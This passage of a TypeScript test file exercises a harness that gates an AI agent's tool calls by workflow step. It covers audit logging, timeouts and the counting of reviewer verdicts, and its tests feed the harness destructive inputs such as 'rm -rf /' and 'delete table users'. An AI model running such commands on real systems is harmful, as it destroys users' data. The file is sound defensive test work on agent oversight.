  ok(block[1]!.test("delete table users"));
});

await test("gateGuidance(verifier) → dispatch-a-task hint", () => {
  const g = gateGuidance(makeStep({ gate: "verifier" }));
  ok(g.includes("Allowed tools: task, subagent, task_status, task_collect, read, loop_enforcer"));
  ok(g.includes("dispatch a task sub-agent"));
});

// ── validateToolCall — audit context ─────────────────
section("validateToolCall — audit context");

await test("gate mode + non-allowed tool at verifier → blocked, EXACTLY ONE handler-side audit (allowed+hint)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/review/SKILL.md", verifierSkillSteps(), 1);
        const res = await handlers.tool_call!({ toolName: "bash", input: { command: "rm -rf /" } });
        ok(res && res.block, "handler blocked the call");
        const blocked = auditEntries.filter((x) => x.event === "blocked");
        equal(blocked.length, 1, "EXACTLY ONE blocked entry (single-audit #357 Task 5)");
        ok(typeof blocked[0]!.reason === "string" && (blocked[0]!.reason as string).includes("blocks this operation"), "reason preserved");
        ok(Array.isArray(blocked[0]!.allowed) && (blocked[0]!.allowed as string[]).includes("task"), "allowed list present");
        ok(typeof blocked[0]!.hint === "string" && (blocked[0]!.hint as string).includes("dispatch a task sub-agent"), "hint present");
        equal(blocked[0]!.step, "review");
        ok(!auditEntries.some((x) => x.event === "allowed"), "no separate allowed entry for a blocked call");
      },
    );
  } finally { auditRelease(); }
});

await test("gate mode + allowed tool at verifier → pure contract: not blocked", () => {
  const r = validateToolCall("task", "", makeStep({ gate: "verifier" }), "gate");
  ok(!r.block);
});

await test("strict mode + non-allowed tool → pure contract: blocked, no audit from validateToolCall", () => {
  const r = validateToolCall("bash", "", makeStep({ gate: "verifier" }), "strict");
  ok(r.block);
  ok((r.reason || "").includes("strict"), "strict reason present");
});

await test("warn mode + would-block call → EXACTLY ONE warn_blocked (no allowed), never blocks", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/review/SKILL.md", verifierSkillSteps(), 1);
        const res = await handlers.tool_call!({ toolName: "bash", input: { command: "git commit -m x" } });
        ok(!res, "warn never blocks");
        const wb = auditEntries.filter((x) => x.event === "warn_blocked");
        equal(wb.length, 1, "EXACTLY ONE warn_blocked entry (would-block single-entry #357 Task 5)");
        deepEqual(wb[0]!.allowed, ["task", "subagent", "task_status", "task_collect", "read", "loop_enforcer"]);
        ok((wb[0]!.hint as string).includes("dispatch a task sub-agent"));
        equal(wb[0]!.step, "review");
        ok(!auditEntries.some((x) => x.event === "allowed"), "no allowed entry for a would-block call");
      },
    );
  } finally { auditRelease(); }
});

await test("warn mode + allowed call → pure contract: not blocked, not would-block", () => {
  const r = validateToolCall("task", "", makeStep({ gate: "verifier" }), "warn");
  ok(!r.block, "not blocked");
  ok(!r.wouldBlock, "not would-block (allowed tool)");
});

await test("warn mode + destructive call at auto step → pure contract: not would-block (auto allows)", () => {
  const r = validateToolCall("bash", "rm -rf /tmp/x", makeStep({ gate: "auto" }), "warn");
  ok(!r.block);
  ok(!r.wouldBlock, "auto gate would not block under gate mode");
});

// ── sequence timeout — park (print) vs pop (interactive) ──
section("sequence timeout — park (print) vs pop (interactive)");

await test("print mode → parks: stack/step preserved, timeout_park audit, timer re-armed", async () => {
  _resetStateForTest();
  auditCapture();
  try {
    const beforeTimers = timerCbs.length;
    _pushSkillForTest("/repo/skills/demo/SKILL.md", verifierSkillSteps(), 1);
    await withEnv({ PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn" }, () => {
      captureStart();
      try {
        handleSequenceTimeout();
      } finally {
        captureStop();
      }
      const stack = _stackForTest();
      equal(stack.length, 1, "stack untouched");
      equal(stack[0]!.stepIndex, 1, "stepIndex preserved");
      const e = auditEntries.find((x) => x.event === "timeout_park");
      ok(e, "timeout_park audit written");
      equal(e!.skill, "/repo/skills/demo/SKILL.md");
      equal(e!.step, 1);
      equal(e!.mode, "warn");
      ok(logs.some((l) => l.includes("parking")), "parking log line");
      ok(!logs.some((l) => l.includes("popping")), "no pop in print mode");
      ok(timerCbs.length === beforeTimers + 1, "timer re-armed after park");
    });
  } finally { auditRelease(); }
});

await test("interactive mode → pops stale skill, restores parent", async () => {
  _resetStateForTest();
  _pushSkillForTest("/repo/skills/parent/SKILL.md", [makeStep({ name: "a" }), makeStep({ name: "b" })], 0);
  _pushSkillForTest("/repo/skills/child/SKILL.md", verifierSkillSteps(), 1);
  await withEnv({ PI_MODE: undefined }, () => {
    captureStart();
    try {
      handleSequenceTimeout();
    } finally {
      captureStop();
    }
    const stack = _stackForTest();
    equal(stack.length, 1, "child popped");
    equal(stack[0]!.path, "/repo/skills/parent/SKILL.md", "parent restored");
    ok(logs.some((l) => l.includes("popping stale")), "pop log line");
    ok(!logs.some((l) => l.includes("parking")), "no park in interactive mode");
  });
});

// ── verifier gate advancement under warn (fake pi) ───
section("verifier gate advancement under warn (fake pi)");

await test("task tool_call → reviewer counted; tool_result → advances to next step under warn", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/task-workflow-standard/SKILL.md", verifierSkillSteps(), 1);

        // dispatch reviewer — warn mode never blocks task
        await handlers.tool_call!({ toolName: "task" });
        const stack = _stackForTest();
        equal(stack[0]!.reviewers.get(1), 1, "reviewer dispatch counted at verifier step");
        const allowed = auditEntries.find((x) => x.event === "allowed");
        ok(allowed && allowed.tool === "task" && allowed.step === "review", "allowed audit for task dispatch");

        // reviewer returns — verifier gate advances despite warn mode
        await handlers.tool_result!({ toolName: "task" });
        equal(_stackForTest()[0]!.stepIndex, 2, "advanced past verifier gate to implement step");
      },
    );
  } finally { auditRelease(); }
});

await test("#1662: a background dispatch's returns-early result does NOT advance the verifier step; the terminal task_collect does", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/bg/SKILL.md", verifierSkillSteps(), 1);

        await handlers.tool_call!({ toolName: "task", input: { background: true } });
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "background reviewer dispatch counted at the verifier step");

        // The returns-early notice — the reviewer has NOT reported yet.
        await handlers.tool_result!({ toolName: "task", details: { background: true, status: "running" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "a background dispatch result must NOT advance the step");

        // A poll that has not finished is still not a verdict.
        await handlers.tool_result!({ toolName: "task_collect", details: { terminal: false, status: "running" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "a not-finished collect must NOT advance the step");

        // The terminal collect IS the reviewer's completion.
        await handlers.tool_result!({ toolName: "task_collect", details: { terminal: true, status: "done" } });
        equal(_stackForTest()[0]!.stepIndex, 2, "the terminal collect advances past the verifier gate");
      },
    );
  } finally { auditRelease(); }
});

await test("#1662 review: re-collecting the SAME terminal task_collect does NOT advance the verifier step twice", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/bg-dedupe/SKILL.md", verifierSkillSteps(), 1);

        // two background reviewers dispatched at the verifier step
        await handlers.tool_call!({ toolName: "task", input: { background: true } });
        await handlers.tool_call!({ toolName: "task", input: { background: true } });
        equal(_stackForTest()[0]!.reviewers.get(1), 2, "two background reviewers counted");

        // the first verdict lands
        await handlers.tool_result!({ toolName: "task_collect", details: { terminal: true, status: "done", run_id: "RUN-A" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "one verdict of two must NOT advance the step");
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "one reviewer still pending");

        // the SAME run re-collected (`task_collect` is idempotent) — must not count again
        await handlers.tool_result!({ toolName: "task_collect", details: { terminal: true, status: "done", run_id: "RUN-A" } });
        equal(_stackForTest()[0]!.stepIndex, 1, "a repeated collect of the same run must NOT advance the step");
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "a repeated collect must not decrement again");

        // the second, distinct verdict advances
        await handlers.tool_result!({ toolName: "task_collect", details: { terminal: true, status: "done", run_id: "RUN-B" } });
        equal(_stackForTest()[0]!.stepIndex, 2, "the second distinct verdict advances the step");
      },
    );
  } finally { auditRelease(); }
});

await test("#1662: gate mode — the reap tools are reachable at a verifier step (the background flow must not deadlock)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(GATE_ENV, async () => {
      sequenceEnforcer(pi as any);
      _pushSkillForTest("/repo/skills/bg-gate/SKILL.md", verifierSkillSteps(), 1);

      // Dispatch is allowed at the verifier step (pre-existing contract).
      const dispatched = await handlers.tool_call!({ toolName: "task", input: { prompt: "review", background: true } });
      ok(!dispatched || !dispatched.block, "task dispatch allowed at the verifier step");
      equal(_stackForTest()[0]!.reviewers.get(1), 1, "background reviewer counted at the verifier step");

      // ...but the tools that observe/reap the lane are the ONLY way the step
      // can advance, so blocking them here is a deadlock: the dispatch is
      // allowed, the returns-early notice does not advance the step, and the
      // reap calls are refused (#1662 review).
      const status = await handlers.tool_call!({ toolName: "task_status", input: { run_id: "RUN-A" } });
      ok(!status || !status.block, "task_status must be allowed at a verifier step");
      const collect = await handlers.tool_call!({ toolName: "task_collect", input: { run_id: "RUN-A" } });
      ok(!collect || !collect.block, "task_collect must be allowed at a verifier step");

      // The reap flow completes in gate mode exactly as in warn mode.
      await handlers.tool_result!({ toolName: "task_collect", details: { terminal: true, status: "done", run_id: "RUN-A" } });
      equal(_stackForTest()[0]!.stepIndex, 2, "the terminal collect advances past the verifier gate in gate mode");
    });
  } finally { auditRelease(); }
});

await test("#1662 review: a refused background dispatch does NOT advance the verifier step (no child, no verdict)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/bg-refused/SKILL.md", verifierSkillSteps(), 1);

        await handlers.tool_call!({ toolName: "task", input: { background: true, cwd: "package.json" } });
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "the dispatch attempt was counted");

        // A pre-spawn refusal (invalid cwd) is built BEFORE the background
        // branch: its details carry `status: "invalid-cwd"` but NO
        // `details.background`. Only the tool INPUT marks it as background.
        // ⛔ IT MUST STILL RELEASE ITS RESERVATION (#2242 review round 6, P2). This row used to
        // assert `reviewers.get(1) === 1` — i.e. it PINNED the leak. The #1662 rationale was that a
        // refusal must not ADVANCE the step, which is preserved; but a refusal means no child exists
        // to collect, so the reservation incremented at `tool_call` can never be satisfied, and each
        // leak converts into one extra genuine verdict the step then needs forever.
        await handlers.tool_result!({
          toolName: "task",
          input: { background: true },
          details: { model: "m", provider: "p", status: "invalid-cwd", retryable: false, error: "bad cwd", cwd: "/nope" },
        });
        equal(_stackForTest()[0]!.stepIndex, 1, "a refused background dispatch must NOT advance the step");
        equal(
          _stackForTest()[0]!.reviewers.get(1),
          undefined,
          "⛔ a refused background dispatch releases its reservation — no child exists to collect it (#2242 R6)",
        );
      },
    );
  } finally { auditRelease(); }
});

await test("#2242: a BLOCKING `fleet-saturated` refusal does NOT advance the verifier step (no verdict, no advance)", async () => {
  // ⛔ THE ROW THE REVIEW ASKED FOR (#2242 review, P1, category-A false PASS). The verifier
  // branch of the tool_result handler read only `step.gate === "verifier"` and the background
  // marker — never `details.status` — so ANY blocking pre-spawn refusal decremented the reviewer
  // reservation and advanced the step with zero verdicts. That was latent while the only such
  // refusals were `invalid-cwd` (a code bug) and `circuit_open` (a breaker); #2242 added one that
  // fires on a MEASURED, routine condition (TASK_SESSION_CEILING_REFUSE=1 on a box at 8x cores) —
  // exactly the box on which a lane is most likely to be dispatching a reviewer. One refused
  // reviewer dispatch then SATISFIED a step that requires a verdict.
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/sat-refused/SKILL.md", verifierSkillSteps(), 1);

        // A BLOCKING dispatch (no `background` anywhere) — the shape that had no marker at all.
        await handlers.tool_call!({ toolName: "task", input: { prompt: "review" } });
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "the dispatch attempt was counted");

        await handlers.tool_result!({
          toolName: "task",
          details: {
            model: "m",
            provider: "p",
            status: "fleet-saturated",
            retryable: false,
            error: "could not dispatch: fleet saturated at 88 sessions on 10 cores (ceiling 80)",
            piProcs: 88,
            cores: 10,
            ceiling: 80,
          },
        });
        equal(_stackForTest()[0]!.stepIndex, 1, "⛔ a refused dispatch must NOT satisfy the verifier step");
        equal(
          _stackForTest()[0]!.reviewers.get(1),
          undefined,
          "the reservation is RELEASED (the dispatch is over) while the step stays open for a real verdict",
        );
        // ⛔ THE AUDIT ROW IS THE DURABLE EVIDENCE (review round 5, P1). `auditLog` takes ONE object,
        // so the earlier `auditLog("verifier-no-verdict", {...})` spread a STRING: the row landed with
        // no `event` key and none of step/outcome/evidence, i.e. the record of "a verifier dispatch
        // produced no verdict" did not exist. Assert the fields, not just that something was written.
        const row = auditEntries.find((x) => x.event === "verifier-no-verdict");
        ok(row, "a `verifier-no-verdict` audit row is written (`auditLog` takes ONE object)");
        equal(row!.step, 1, "the row names the step that stayed open");
        equal(row!.outcome, "refused", "the row names the classification outcome");
        ok(String(row!.evidence).includes("fleet-saturated"), `the row carries the evidence (got ${row!.evidence})`);
        // ⛔ `ts` IS THE READER'S ADMISSION TEST (#2242 review round 6, P1). `readEnforcementLog`
        // drops any row whose `ts` is not a string into `skipped`, and `auditLog` does NOT stamp it —
        // so a ts-less row is on disk but unreadable, which reads as "no refusal ever happened".
        // `step_name` matches the convention every other event row in this file follows.
        ok(typeof row!.ts === "string" && row!.ts.length > 0, "the row carries `ts` — without it the reader drops it as malformed");
        equal(row!.step_name, "review", "the row carries the step NAME, so a name filter finds it");
        // …and a REAL verdict afterwards still advances it, so the fix cannot deadlock the step.
        // A CLEAN task success carries `{model, provider}` and NO `exitCode` (see
        // `classifySpawnOutcome`: an emitted `exitCode` means a non-clean composition), so this is
        // the shape a reviewer that actually reported arrives in.
        await handlers.tool_call!({ toolName: "task", input: { prompt: "review" } });
        await handlers.tool_result!({ toolName: "task", details: { model: "m", provider: "p" } });
        equal(_stackForTest()[0]!.stepIndex, 2, "a genuine verdict still advances the step");
      },
    );
  } finally { auditRelease(); }
});

await test("#2242: the pre-existing `invalid-cwd` / `circuit_open` blocking refusals are closed by the same classification", async () => {
  // This hole predates #2242 — it is pinned here because the fix is shared, so a regression in
  // one class cannot be excused as "the other status".
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/cwd-refused/SKILL.md", verifierSkillSteps(), 1);
        for (const status of ["invalid-cwd", "circuit_open"]) {
          await handlers.tool_call!({ toolName: "task", input: { prompt: "review" } });
          await handlers.tool_result!({ toolName: "task", details: { status, retryable: false } });
          equal(_stackForTest()[0]!.stepIndex, 1, `a blocking \`${status}\` refusal must not advance the step`);
        }
      },
    );
  } finally { auditRelease(); }
});

await test("#2242 R5: a refusal with a SECOND reviewer still in flight releases only ITS reservation", async () => {
  // ⛔ THE REGRESSION THE FIRST FIX INTRODUCED (review round 5, P1). Releasing with
  // `reviewers.delete(...)` wipes EVERY outstanding reservation for the step, not just this
  // dispatch's. With two reviewers in flight, one refusal zeroed the count and the SECOND
  // reviewer's GENUINE verdict then read `current = 0`, skipped the advance block, and was silently
  // discarded — the step wedged forever. It failed CLOSED, which is why nothing reddened: the cost
  // was a lane re-dispatching reviewers blind, with no error to read. `reviewers` is a COUNT.
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/sat-pair/SKILL.md", verifierSkillSteps(), 1);

        await handlers.tool_call!({ toolName: "task", input: { prompt: "review one" } });
        await handlers.tool_call!({ toolName: "task", input: { prompt: "review two" } });
        equal(_stackForTest()[0]!.reviewers.get(1), 2, "both dispatches are counted");

        // ONE of the two is refused: exactly one reservation is released, so the count is 1 — not absent.
        await handlers.tool_result!({ toolName: "task", details: { status: "fleet-saturated", retryable: false } });
        equal(_stackForTest()[0]!.reviewers.get(1), 1, "⛔ exactly ONE reservation is released, not all of them");
        equal(_stackForTest()[0]!.stepIndex, 1, "the refusal still does not advance the step");

        // The surviving reviewer's real verdict must still advance the step.
        await handlers.tool_result!({ toolName: "task", details: { model: "m", provider: "p" } });
        equal(_stackForTest()[0]!.stepIndex, 2, "⛔ the second reviewer's genuine verdict still advances the step");
      },
    );
  } finally { auditRelease(); }
});

await test("#2242 R5: a terminal task_collect whose CHILD reported nothing does NOT advance the verifier step", async () => {
  // ⛔ THE COMPOSED PAYLOAD IS ONE LEVEL DOWN (review round 5, P1). A collect view carries the child's
  // payload at `view.details`, and `classifySpawnOutcome` reads `exitCode` from the object it is
  // HANDED. Classifying the VIEW alone means a signal-death (`exitCode: null`) or clean-empty
  // (`exitCode: 0`) child reads as the view's own `status: "done"` → a VERDICT → the step advances
  // with zero verdicts, which is the exact #2665 false PASS the shared classifier exists to close.
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/sat-collect/SKILL.md", verifierSkillSteps(), 1);
        await handlers.tool_call!({ toolName: "task", input: { prompt: "review", background: true } });
        for (const exitCode of [null, 0]) {
          await handlers.tool_result!({
            toolName: "task_collect",
            details: {
              run_id: `run-${String(exitCode)}`,
              status: "done",
              terminal: true,
              details: { model: "m", provider: "p", exitCode },
            },
          });
          equal(
            _stackForTest()[0]!.stepIndex,
            1,
            `⛔ a child that reported nothing (exitCode=${String(exitCode)}) must not satisfy the verifier step`,
          );
        }
      },
    );
  } finally { auditRelease(); }
});

await test("warn mode: sequence timer does NOT park a backdated checkpoint owner (park is gate/strict-only; re-arm persists)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/check/SKILL.md", checkpointSkillSteps(), 0);
        backdateCheckpoint(6); // stall > 5 min
        const before = timerCbs.length;
        handleSequenceTimeout(process.env, ["-p"]);
        ok(!auditEntries.some((x) => x.event === "checkpoint_block_recovery"), "warn mode: no park — recovery-signal noise in a success path (warn auto-advances)");
        equal(timerCbs.length, before + 1, "timer re-armed");
      },
    );
  } finally { auditRelease(); _setTokenFileForTest(null); }
});

await test("timeout wiring — firing the scheduled timer callback parks in print mode", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/demo/SKILL.md", verifierSkillSteps(), 1);
        const before = timerCbs.length;
        await handlers.tool_call!({ toolName: "read" });
        equal(timerCbs.length, before + 1, "tool_call re-armed the sequence timer");
        const cb = timerCbs[timerCbs.length - 1]!;
        cb(); // fire the 10-min idle timeout
        const stack = _stackForTest();
        equal(stack.length, 1, "parked, not popped");
        equal(stack[0]!.stepIndex, 1, "step preserved across timeout");
        ok(auditEntries.some((x) => x.event === "timeout_park"), "timeout_park audited via real timer path");
      },
    );
  } finally { auditRelease(); }
});

// ── #229 review P2-4: checkpoint warn branch + override-park + empty-stack ──
section("review-229: checkpoint warn, gate-override park, empty-stack no-op");

await test("verifier step under warn emits warn_blocked with mode (was mislabeled 'checkpoint step' — it exercises verifierSkillSteps at stepIndex 1)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", PI_ENFORCER_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/check/SKILL.md", verifierSkillSteps(), 1);
        await handlers.tool_call!({ toolName: "bash" });
        ok(auditEntries.some((x) => x.event === "warn_blocked" && x.mode === "warn"),
          "warn_blocked audited with mode:warn");
      },
    );
  } finally { auditRelease(); }
});

await test("print + explicit gate override: timeout still parks, never pops", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        _pushSkillForTest("/repo/skills/demo/SKILL.md", verifierSkillSteps(), 1);
        const before = timerCbs.length;
        await handlers.tool_call!({ toolName: "read" });
        equal(timerCbs.length, before + 1, "gate-override print still arms the timer");
        timerCbs[timerCbs.length - 1]!();
        const stack = _stackForTest();
        equal(stack.length, 1, "print+gate override parks, not pops");
        ok(auditEntries.some((x) => x.event === "timeout_park" && x.mode === "gate"),
          "timeout_park audited with mode:gate");
      },
    );
  } finally { auditRelease(); }
});

await test("empty-stack timeout fires harmlessly", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_MODE: "print", AGENT_SEQUENCE_MODE: undefined, AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        const before = timerCbs.length;
        await handlers.tool_call!({ toolName: "read" });
        equal(timerCbs.length, before, "no timer armed with empty stack (no active skill)");
        ok(true, "empty-stack tool_call completed without throwing");
      },
    );
  } finally { auditRelease(); }
});

// ── #377: audit session_id schema + enforcement.jsonl reader ──
section("#377 session attribution (audit session_id)");

await test("session_start captures ctx session id and startup audit entry carries it", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        // ctx with sessionManager.getSessionId() → authoritative in-process source.
        const ctx = { sessionManager: { getSessionId: () => "sess-377a" } };
        await handlers.session_start!({ type: "session_start", reason: "startup" }, ctx);
        const startup = auditEntries.find((x) => x.event === "startup");
        ok(startup, "startup entry emitted");
        equal(startup!.session_id, "sess-377a", "startup entry carries the ctx session id");
        equal(_auditSessionIdForTest(), "sess-377a", "module captured id from ctx (ctx-first)");
      },
    );
  } finally { auditRelease(); }
});

await test("no ctx → session_id is null on entries (always-present key)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        await handlers.session_start!(); // no ctx → no session id
        const startup = auditEntries.find((x) => x.event === "startup");
        ok(startup, "startup entry emitted");
        ok("session_id" in startup!, "session_id key always present");
        equal(startup!.session_id, null, "unresolvable session → null, not missing-key ambiguity");
      },
    );
  } finally { auditRelease(); }
});

await test("env PI_SESSION_ID is NOT consulted (ctx-only — closes the inherited-env misattribution channel)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      // Host env carries an (inherited, outer-session) id; no ctx → must NOT
      // stamp it (a nested pi inside an outer bash tool inherits the outer id).
      { PI_SESSION_ID: "sess-env-outer", PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        await handlers.session_start!(); // no ctx
        const startup = auditEntries.find((x) => x.event === "startup");
        equal(startup!.session_id, null, "env PI_SESSION_ID is never used as a fallback (probe-misattribution channel closed)");
      },
    );
  } finally { auditRelease(); }
});

await test("blocked/allowed entries carry the ctx session id at the tool_call boundary", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        const ctx = { sessionManager: { getSessionId: () => "sess-377b" } };
        await handlers.session_start!({ type: "session_start", reason: "startup" }, ctx);
        // blocked at a pending checkpoint
        _pushSkillForTest("/repo/skills/check/SKILL.md", [makeStep({ name: "check", gate: "checkpoint", token_phase: "plan" })], 0);
        await handlers.tool_call!({ toolName: "bash", toolCallId: "s1", input: { command: "rm -rf /" } }, ctx);
        const blocked = auditEntries.filter((x) => x.event === "blocked");
        ok(blocked.length >= 1, "blocked entry present");
        ok(blocked.every((x) => x.session_id === "sess-377b"), "blocked entries carry the ctx session id");
      },
    );
  } finally { auditRelease(); }
});

await test("captureAuditSession never throws on a throwing ctx.sessionManager getter (stale runner)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        // pi's ctx.sessionManager is a lazy getter that can throw (assertActive
        // on a stale runner) — capture must swallow, never propagate.
        const staleCtx = { get sessionManager() { throw new Error("stale runner"); } };
        await handlers.session_start!({ type: "session_start", reason: "startup" }, staleCtx as any);
        const startup = auditEntries.find((x) => x.event === "startup");
        ok(startup, "startup entry STILL emitted despite throwing ctx getter");
        equal(startup!.session_id, null, "unresolvable (throwing) ctx → null, no throw");
        // subsequent ctx-less handler also does not throw
        await handlers.session_shutdown!();
        ok(true, "session_shutdown with no ctx completed without throwing");
      },
    );
  } finally { auditRelease(); }
});

await test("module-level captured session id is dropped at session_shutdown (no cross-session bleed)", async () => {
  _resetStateForTest();
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "gate", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        const ctx = { sessionManager: { getSessionId: () => "sess-shutdown" } };
        await handlers.session_start!({ type: "session_start", reason: "startup" }, ctx);
        equal(_auditSessionIdForTest(), "sess-shutdown", "captured before shutdown");
        await handlers.session_shutdown!();
        equal(_auditSessionIdForTest(), null, "dropped at shutdown — a stale write can never be misattributed");
      },
    );
  } finally { auditRelease(); }
});

await test("_setAuditSessionIdForTest(null) deactivates the override (sibling-seam convention)", async () => {
  _resetStateForTest();
  _setAuditSessionIdForTest("sess-override-1");
  equal(_auditSessionIdForTest(), "sess-override-1", "override captured");
  _setAuditSessionIdForTest(null);
  const { pi, handlers } = fakePi();
  auditCapture();
  try {
    await withEnv(
      { PI_SESSION_ID: undefined, PI_MODE: "print", AGENT_SEQUENCE_MODE: "warn", AGENT_STATE_MACHINE: undefined, ELDATO_STATE_MACHINE: undefined },
      async () => {
        sequenceEnforcer(pi as any);
        await handlers.session_start!(); // ctx-less, override deactivated
        const startup = auditEntries.find((x) => x.event === "startup");
        equal(startup!.session_id, null, "null deactivates — a ctx-less session_start resolves to null, not a forced value");
      },
    );
  } finally { auditRelease(); _resetStateForTest(); }
});

await test("_resetStateForTest clears the session override + captured id (reset contract)", async () => {
  _resetStateForTest();
  _setAuditSessionIdForTest("sess-override-1");
  equal(_auditSessionIdForTest(), "sess-override-1", "override captured");
  _resetStateForTest();
  equal(_auditSessionIdForTest(), null, "reset drops captured id");
});

